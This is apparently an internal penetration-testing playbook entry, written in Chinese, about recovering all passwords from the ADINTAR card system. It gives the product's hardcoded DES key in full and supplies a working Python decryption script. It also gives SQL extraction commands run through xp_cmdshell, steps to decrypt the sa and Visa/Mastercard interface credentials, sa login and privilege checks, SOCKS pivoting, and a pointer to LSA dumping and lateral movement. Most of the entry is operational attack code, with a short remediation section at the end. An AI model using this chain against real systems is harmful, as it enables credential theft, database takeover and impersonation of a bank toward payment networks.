# ADINTAR 卡系统：硬编码 DES 密钥 → 全量口令离线还原

> 覆盖三层口令面：应用用户表/历史表、**支付网络接口/主机账号表 dbo.clpar02**、应用连接配置文件（sa / CLUSER）。
> 正文中的主机、库名、账号口令一律占位或 <REDACTED>，复用时按现场替换。

## 0. 先认模式（30 秒判据）

看到下面三条同时成立，就直接按本条走，不要送去 hashcat：

1. 口令列是**定长 32 位十六进制**（不是 40/64/160 hex，也不带 `$`/`{SSHA}` 前缀）；
2. **第二段 16 hex 在多行里完全重复**（同一 16 位尾巴出现在几十上百行）——说明是 ECB 逐块加密，且短口令（≤8 字节）被同一个 8 字节空格块补齐；
3. 同一制品/站点目录里能翻到 VB6/VB.NET 源码（`*.cls`/`*.bas`）或老 ASP 代码，含 `DES`、`m_key`、`fCharToHex` 之类字样。

反例（别走本条）：32 hex 但每行尾巴都不同 → 可能是 MD5 或真哈希；64 hex → SHA-256；带 salt 字段 → 先看是不是逐行加盐。

## 1. 前置条件

- **能读应用源码目录**（任一即可）：SMB 管理共享/普通共享只读（IIS AppPool 身份常常就够）、webshell、任意文件读、发布包/备份、SQL 侧 `OPENROWSET(BULK)`。
  典型位置：`\\&lt;APP_HOST&gt;\&lt;APP_DIR&gt;\MasVentas\Adintar\Fuentes\comun\DES.cls`（同族产品路径会变，按 `DES.cls`/`Crypto*.cls` 搜）。
- **能取到口令列**（任一即可）：一个只读 SQL 登录（实测只读账号即可完成全量还原，不需要 sysadmin）、库备份、或已有一个 `xp_cmdshell`（用 `sqlcmd -E` 走本机 Windows 认证连目标实例，无需另知口令）。
- 本地：`python3` + `pycryptodome`（`pip install pycryptodome`）。
- **纪律**：全程只读 SELECT；不要 UPDATE 口令字段；解出的口令不要写进报告正文/截图。

## 2. 定位密钥（源码）

```
cmd /c type \\&lt;APP_HOST&gt;\&lt;APP_DIR&gt;\MasVentas\Adintar\Fuentes\comun\DES.cls
```

关键片段形态：

```vb
Private Const m_key = "GaLLyFeRR"          ' 硬编码，DES 只取前 8 字节 → GaLLyFeR
...
mData.wd = wValue
DES mData, mKey, mCipher
m_value = fCharToHex(Left(mCipher.wd, 8))    ' 第一块 → 16 hex
mData.wd = Mid(wValue, 9)
DES mData, mKey, mCipher
m_value = m_value + fCharToHex(Left(mCipher.wd, 8))  ' 第二块 → 再 16 hex
```

结论：**口令按 8 字节分块、不足补空格到 16 字节、DES-ECB 加密、拼接成 32 hex**。DES 密钥 8 字节，所以 `GaLLyFeRR` 的第 9 个字符 `R` 不参与运算。

若换到同族产品：`grep -riE 'm_key|Private Const.*key|DES |TripleDES' &lt;源码目录&gt;`，别只认文件名。

## 3. 正控自校验（必做，1 行）

```python
from Crypto.Cipher import DES
print(DES.new(b'GaLLyFeR', DES.MODE_ECB).encrypt(b'        ').hex().upper())
# 期望：DBDC93F95B9BCD2E
```

判据：库中「空白口令」行的值应为 `DBDC93F95B9BCD2E DBDC93F95B9BCD2E`；所有 ≤8 字符口令的第二块也应为该值。三处对得上，算法与密钥即确定，随后批量解属于机械操作。

对不上就停下查：① key 是否被取前 7/9 字节；② 是否其实是 3DES 或 CBC（第二块会受前块影响，不会全局相同）；③ 填充是 `\0` 还是空格（改 `rstrip`）；④ 有的实现按 4 字节分组再拼 hex。

## 4. 取口令列（SQL 侧，只读）

先枚举到底有哪些口令列（别只打已知的那几张表）：

```sql
-- 经 xp_cmdshell + 本机 Windows 认证走 sqlcmd，不需要另知口令
EXEC master..xp_cmdshell 'sqlcmd -S 127.0.0.1,&lt;PORT&gt; -E -h -1 -W -w 4000 -s"|" -Q "
SET NOCOUNT ON;
SELECT s.name+''|''+t.name+''|''+c.name
FROM &lt;DB&gt;.sys.columns c
JOIN &lt;DB&gt;.sys.tables t ON c.object_id=t.object_id
JOIN &lt;DB&gt;.sys.schemas s ON t.schema_id=s.schema_id
WHERE c.name LIKE ''%pass%'' OR c.name LIKE ''%pwd%''
   OR c.name LIKE ''%clave%'' OR c.name LIKE ''%hash%''"'
```

逐表导出（用 `|` 拼成一行，避免多列截断；行数大时 gzip+base64 回传）：

```sql
SELECT 'U|'+login+'|'+passwd FROM &lt;DB&gt;.dbo.&lt;USERS_TABLE&gt;;
SELECT 'H|'+&lt;user_col&gt;+'|'+Passwd FROM &lt;DB&gt;.dbo.&lt;HISTORY_TABLE&gt;;
-- 接口/主机账号（有这张表就直接导，见 §7b）
SELECT 'C|'+userid+'|'+password FROM &lt;DB&gt;.dbo.clpar02;
SELECT 'C2|'+userid_2+'|'+password_2 FROM &lt;DB&gt;.dbo.clpar02;
```

本环境实测规模可作参照：口令列命中 117 个，实质口令列 4 张表（当前用户 75 行、历史 845 行等），930 行拼成 61,889 字节，gzip 后 13,943 字节——一次回传即可，不用分页。

## 5. 批量解密

```python
#!/usr/bin/env python3
import re, sys, json
from Crypto.Cipher import DES

KEY = b'GaLLyFeR'          # 源码 m_key "GaLLyFeRR" 的前 8 字节
assert DES.new(KEY, DES.MODE_ECB).encrypt(b'        ').hex().upper() == 'DBDC93F95B9BCD2E'

def dec(s: str):
    s = s.strip()
    if not re.fullmatch(r'[0-9A-Fa-f]{32}', s):
        return None
    b  = DES.new(KEY, DES.MODE_ECB).decrypt(bytes.fromhex(s[:16]))
    b += DES.new(KEY, DES.MODE_ECB).decrypt(bytes.fromhex(s[16:]))
    return b.decode('latin-1').rstrip(' ')

rows = []
for line in open(sys.argv[1], encoding='utf-8', errors='replace'):
    parts = line.rstrip('\n').split('|')
    if len(parts) != 3:
        continue
    tag, user, pwd = parts
    rows.append({'tag': tag, 'user': user, 'plain': dec(pwd)})

# 判据：全部行解出且全可打印（除极少数非 ASCII 老代码页字符）
bad = [r for r in rows if r['plain'] is None]
print('rows=%d undecodable=%d' % (len(rows), len(bad)))
json.dump(rows, open('decrypted.json', 'w'), ensure_ascii=False, indent=1)
```

**判据**：`undecodable=0` 且解出的串长度 ≤16、无控制字符。若出现大量乱码，说明 key/填充/字节序判定错了，回去做第 3 步正控。

顺带产出复用统计（这是提权面的大小，不是漏洞本身）：按明文分组计数，常见结果是几十个账号共用 2~3 个口令、管理员口令为空。本环境 845 条历史里得到 682 个唯一明文，最大簇 19 人共用同一口令。

## 6. 证明解出的就是「应用真口令」（关键一步）

很多人止步于"解出来了"，但可打印 ≠ 能登录。用应用自己的校验函数做**单发**验证（存在该存储过程时最直接）：

```sql
-- @sPassword 传的是密文（应用前端上传的就是 32 hex），不是明文
EXEC &lt;DB&gt;.dbo.gfsp_valida_usuario @sLogin='&lt;USER&gt;', @sPassword='&lt;32HEX&gt;';
```

其实现等价于 `SELECT 1 FROM &lt;USERS_TABLE&gt; WHERE login=@sLogin AND Passwd=@sPassword`。

- 解出的密文 → 返回 1 行；错误口令 → 0 行（阴性对照必做一次）。
- 两者都成立，才能断言"还原明文即应用登录口令"。
- 若没有这个存储过程：走正常登录页，用明文口令 + 抓包看前端是否本地加密后提交（是则把你的明文按同算法加密再发）。

## 7. 同目录配置：数据库 sa / 应用连接账号

应用目录里通常并排放着连接配置，值同样是被这条 DES 加密的：

```
Config\Conexion.ini        LOGIN=sa      PASSWORD=&lt;32 hex&gt;
Config\conexion_cl.ini     LOGIN=&lt;app_db_user&gt;  PASSWORD=&lt;32 hex&gt;
adparam (库表或 bcp 配置)  bcp_login=sa  bcp_password=&lt;32 hex&gt;  bcp_server=&lt;SQL_HOST&gt;,&lt;PORT&gt;
```

对两个 16 hex 段分别解即可（口令 ≤8 字符时第二块恒为 `DBDC93F95B9BCD2E`，这也是快速判"是不是同一条 DES"的旁证）。

拿到 sa 口令后：

```bash
sqlcmd -S &lt;SQL_HOST&gt;,&lt;PORT&gt; -U sa -P '&lt;REDACTED&gt;' -l 10 -C \
  -Q "SELECT SUSER_SNAME(), DB_NAME(), IS_SRVROLEMEMBER('sysadmin'), HAS_PERMS_BY_NAME(NULL,NULL,'CONTROL SERVER')"
```

判据：`sysadmin=1` 且 `CONTROL SERVER=1`。随后 `EXEC xp_cmdshell 'whoami & hostname'` 判命令执行身份（sysadmin 默认可开）。**每个实例只试 1~2 次**，`18456 Login failed` 是"该实例没这个登录"，TCP 拒绝是"端口没监听"，都不是凭据错误。

内网不可直连时经 SOCKS 打：`proxychains`/`socks5://` 或先做本地端口转发，再用 `impacket mssqlclient.py`。

## 7b. dbo.clpar02：支付网络接口/主机账号口令（Visa/MC 接入面）

ADINTAR 的卡系统把**对外支付网络接口账号**也存在同一张表里，同一套 DES 逻辑，同一把 key。这一点比应用用户表更要紧：解出来的是机构侧接口账号，可用于冒充本行向卡组织/收单接口提交或查询交易。

### 7b.1 表结构（去掉客户名后的形态）

```sql
SELECT hostadmin, profile, descri, userid, password, userid_2, password_2
FROM &lt;DB&gt;.dbo.clpar02;
```

实测 3 行，形态如下（口令已脱敏）：

```
hostadmin | profile | descri                | userid    | password                          | userid_2 | password_2
----------+---------+-----------------------+-----------+-----------------------------------+----------+--------------------------------------
&lt;H1&gt;     | 1       | &lt;PROFILE&gt; - Visa      | &lt;ACC_A&gt;   | 39C91B7AB4016CAD DBDC93F95B9BCD2E | &lt;ACC_C&gt;  | 5D75F0BEA4B88E01 DBDC93F95B9BCD2E
&lt;H2&gt;     | 1       | &lt;PROFILE&gt; - MC        | &lt;ACC_B&gt;   | F47F421A8A4392AA DBDC93F95B9BCD2E | &lt;NULL&gt;   | &lt;NULL&gt;
```

判据（比 §3 更强的现场证据）：**三行 `password` 的第二段都是 `DBDC93F95B9BCD2E`**，且 `userid` / `userid_2` 长度均 ≤8 —— 说明口令全是短口令，两个 8 字节块里第二块就是 8 个空格，因此 §3 的正控在真实数据上直接命中。

### 7b.2 一条命令解全部

```python
from Crypto.Cipher import DES
KEY = b'GaLLyFeR'
def dec32(h):
    h = h.strip()
    b  = DES.new(KEY, DES.MODE_ECB).decrypt(bytes.fromhex(h[:16]))
    b += DES.new(KEY, DES.MODE_ECB).decrypt(bytes.fromhex(h[16:]))
    return b.decode('latin-1').rstrip(' ')
```

- 第一块（`39C91B7AB4016CAD` 之类）解出 8 字节明文口令；第二块解出 8 个空格，`rstrip` 掉。
- 同一张表里的 `userid` / `userid_2` 是**账号名**，与口令正交；报告里只写账号名与"口令已离线还原"，不写明文。
- 每解出一组，用一次真实接口/应用登录做单发验证（1 次即可，别连打免得触发锁定），成功即闭环；无接口可达时，至少要证明 `dec32()` 与 §3 正控一致且输出全部可打印。

### 7b.3 影响面写法定式

> 只要攻击者拥有该实例的**任意只读登录**（或一份库备份），无需爆破即可离线还原全部接口账号与主机账号口令，进而以机构身份调用卡组织/收单接口。属于"可逆加密未提供任何机密性保护"，不是"口令强度不足"。

### 7b.4 同库其它同算法表

- 应用用户表（本环境 75 行）与历史口令表（本环境 820+ 行）同算法，同一 `dec32()` 通吃；历史表往往是最大泄露面。
- 解出后先看是否与 `userid` 相同（不少老系统接口账号名=口令），可直接作为弱口令复用线索。

## 8. 已验证边界（复用时注意）

- 算法、key、正控、全量还原：**100% 可复算**，两轮独立取证一致（用户表 75 行 + 历史 845 行；clpar02 3 行）。
- **登录判权**：已由本条材料补做——以离线还原的 sa 口令单发登录 `:4149`，`IS_SRVROLEMEMBER('sysadmin')=1`、`HAS_PERMS_BY_NAME(...,'CONTROL SERVER')=1`。口令值不入库（`&lt;REDACTED&gt;`），复用时用自己解出的值。
- clpar02 三组接口口令的**明文已脱敏**，仅在现场解出后自行做一次接口/应用登录确认可用性；不要直接引用本条里的"账号名=口令"结论。

## 9. 失败排查

| 现象 | 含义 | 处理 |
|---|---|---|
| 解出大量乱码 / 控制字符 | key 错、填充字符不是空格、或其实是 CBC/3DES | 回第 3 步逐项对照；CBC 需 IV 且第二块不会全局相同 |
| 只有第二块对得上，第一块全错 | 分段顺序反了（先 `Mid(9)` 再 `Left(8)`） | 交换两段 |
| 解出可打印但应用登录失败 | 明文只是历史口令 / 字段存的是旧格式 | 试历史表里的最新一条；或前端提交前再做一次客户端加密 |
| 32 hex 但每行尾巴都不同 | 不是本条模式 | 可能是 MD5/SHA 或逐行加盐，换思路 |
| 库里的值长度 16/24/40 | 别的算法 | 16=可能是 MD5 前 16？按 32 位 hex 补零或换条目 |
| `type \\HOST\share\...` Access denied | 共享权限不足 | 换 IIS AppPool/服务账号身份执行；或从 SQL 侧 `OPENROWSET(BULK)` 读 |
| xp_cmdshell 报 `output` 为空 | 未启用或返回被吞 | `sp_configure 'show advanced options',1; RECONFIGURE;`（**写操作，需授权**） |

## 10. 修复建议（给报告用）

1. 轮换并禁用 `sa`，关闭 `xp_cmdshell`；应用改用最小权限登录。
2. 放弃可逆加密：改加盐慢哈希（bcrypt/argon2/PBKDF2），且**密钥不得出现在源码里**（现在任何人读到源码即可离线还原全量口令）。
3. **立即轮换 clpar02 里的所有支付网络接口/主机账号口令**（已被离线还原即视为泄露），并改为密钥库托管、定期轮换、按接口最小权限授权。
4. 管理员账号设强口令，全员改密；清理历史口令表（历史本身就是最大泄露面）。
5. 收紧源码共享与配置文件 ACL，配置中的连接串改走托管身份/密钥库。

## 11. 归属

- 拿到库身份后的动作（`xp_cmdshell` 取证、`reg save` + secretsdump 提 LSA、横向复用其它实例）见库内 `mssql-xpcmdshell-*` 与 `tandem-emx-aut-3des-sql-cred-multi-instance-sysadmin` 条目。
- 凭据来源是**源码密钥 + 可逆加密离线还原**，不是爆破；报告里必须写"离线还原"，否则会被判为噪声攻击。